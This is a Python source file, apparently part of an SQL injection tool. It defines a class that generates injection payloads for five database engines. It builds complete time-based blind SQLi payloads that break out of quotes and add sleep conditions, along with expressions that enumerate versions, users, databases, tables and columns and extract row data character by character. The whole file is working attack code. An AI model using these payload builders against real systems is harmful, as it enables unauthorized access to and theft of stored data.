class DBMS:
    """Per-DBMS SQL expression builders."""

    def __init__(self, name: str):
        self.name = name.lower()

    def substr(self, expr: str, pos: int, length: int = 1) -> str:
        if self.name == "mssql":
            return f"SUBSTRING({expr},{pos},{length})"
        return f"SUBSTR({expr},{pos},{length})"

    def ascii_expr(self, expr: str) -> str:
        if self.name == "sqlite":
            return f"UNICODE({expr})"
        return f"ASCII({expr})"

    def cmp_op(self, expr: str, value: int) -> str:
        return f"{self.ascii_expr(expr)} > {value}"

    def concat(self, *parts: str) -> str:
        if self.name == "mssql":
            return " + ".join(parts)
        if self.name == "mysql":
            return "CONCAT(" + ",".join(parts) + ")"
        return " || ".join(parts)

    def sleep_expr(self, seconds: int) -> str:
        """Return a boolean-safe SQL expression that sleeps `seconds` when `{cond}` is true.

        Note: MSSQL requires stacked queries (`IF ({cond}) WAITFOR DELAY ...`); use
        `sleep_payload()` for full injection payloads across all DBMS engines.
        Real SQLite has no native SLEEP() function (only works with a custom UDF).
        """
        if self.name == "mssql":
            return f"IF ({{cond}}) WAITFOR DELAY '0:0:{seconds}'"
        if self.name == "oracle":
            return f"(CASE WHEN ({{cond}}) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',{seconds}) ELSE 0 END) IS NOT NULL"
        if self.name == "postgres":
            return f"(SELECT CASE WHEN ({{cond}}) THEN (SELECT 1 FROM pg_sleep({seconds})) ELSE 1 END)=1"
        if self.name == "mysql":
            return f"IF(({{cond}}),SLEEP({seconds}),0)=0"
        return f"(CASE WHEN ({{cond}}) THEN SLEEP({seconds}) ELSE 0 END)=0"

    def sleep_payload(self, base_value: str, cond: str, seconds: int,
                      quote_char: str = "'", comment: str = "--") -> str:
        """Build a full time-based SQLi payload for the configured DBMS."""
        if self.name == "mssql":
            return f"{base_value}{quote_char}; IF ({cond}) WAITFOR DELAY '0:0:{seconds}'{comment}"
        expr = self.sleep_expr(seconds).format(cond=cond)
        return f"{base_value}{quote_char} AND {expr}{comment}"

    def version_expr(self) -> str:
        return {
            "sqlite": "sqlite_version()",
            "mysql": "VERSION()",
            "mssql": "@@VERSION",
            "postgres": "VERSION()",
            "oracle": "(SELECT banner FROM v$version WHERE ROWNUM=1)",
        }.get(self.name, "sqlite_version()")

    def user_expr(self) -> str:
        return {
            "sqlite": "'sqlite'",
            "mysql": "CURRENT_USER()",
            "mssql": "SYSTEM_USER",
            "postgres": "CURRENT_USER",
            "oracle": "USER",
        }.get(self.name, "'sqlite'")

    def dbs_expr(self) -> str:
        return {
            "mysql": "(SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata)",
            "mssql": "(SELECT STRING_AGG(name, ',') FROM sys.databases)",
            "postgres": "(SELECT string_agg(datname, ',') FROM pg_database)",
            "oracle": "(SELECT LISTAGG(username, ',') WITHIN GROUP (ORDER BY username) FROM all_users)",
            "sqlite": "'main'",
        }.get(self.name, "'main'")

    def tables_expr(self) -> str:
        return {
            "sqlite": "(SELECT GROUP_CONCAT(name, ',') FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%')",
            "mysql": "(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())",
            "mssql": "(SELECT STRING_AGG(name, ',') FROM sys.tables)",
            "postgres": "(SELECT string_agg(tablename, ',') FROM pg_tables WHERE schemaname='public')",
            "oracle": "(SELECT LISTAGG(table_name, ',') WITHIN GROUP (ORDER BY table_name) FROM user_tables)",
        }.get(self.name, "(SELECT GROUP_CONCAT(name, ',') FROM sqlite_master WHERE type='table')")

    def columns_expr(self, table: str) -> str:
        safe = table.replace("'", "''")
        return {
            "sqlite": f"(SELECT GROUP_CONCAT(name, ',') FROM pragma_table_info('{safe}'))",
            "mysql": f"(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='{safe}')",
            "mssql": f"(SELECT STRING_AGG(name, ',') FROM sys.columns WHERE object_id=OBJECT_ID('{safe}'))",
            "postgres": f"(SELECT string_agg(column_name, ',') FROM information_schema.columns WHERE table_name='{safe}')",
            "oracle": f"(SELECT LISTAGG(column_name, ',') WITHIN GROUP (ORDER BY column_name) FROM user_tab_columns WHERE table_name=UPPER('{safe}'))",
        }.get(self.name, f"(SELECT GROUP_CONCAT(name, ',') FROM pragma_table_info('{safe}'))")

    def data_expr(self, table: str, column: str, row: int) -> str:
        # row is 0-based; oracle/mssql use different row-limiting
        if self.name == "mysql":
            return f"(SELECT {column} FROM {table} LIMIT 1 OFFSET {row})"
        if self.name == "mssql":
            return f"(SELECT {column} FROM {table} ORDER BY (SELECT NULL) OFFSET {row} ROWS FETCH NEXT 1 ROWS ONLY)"
        if self.name == "oracle":
            return f"(SELECT {column} FROM {table} OFFSET {row} ROWS FETCH NEXT 1 ROWS ONLY)"
        return f"(SELECT {column} FROM {table} LIMIT 1 OFFSET {row})"
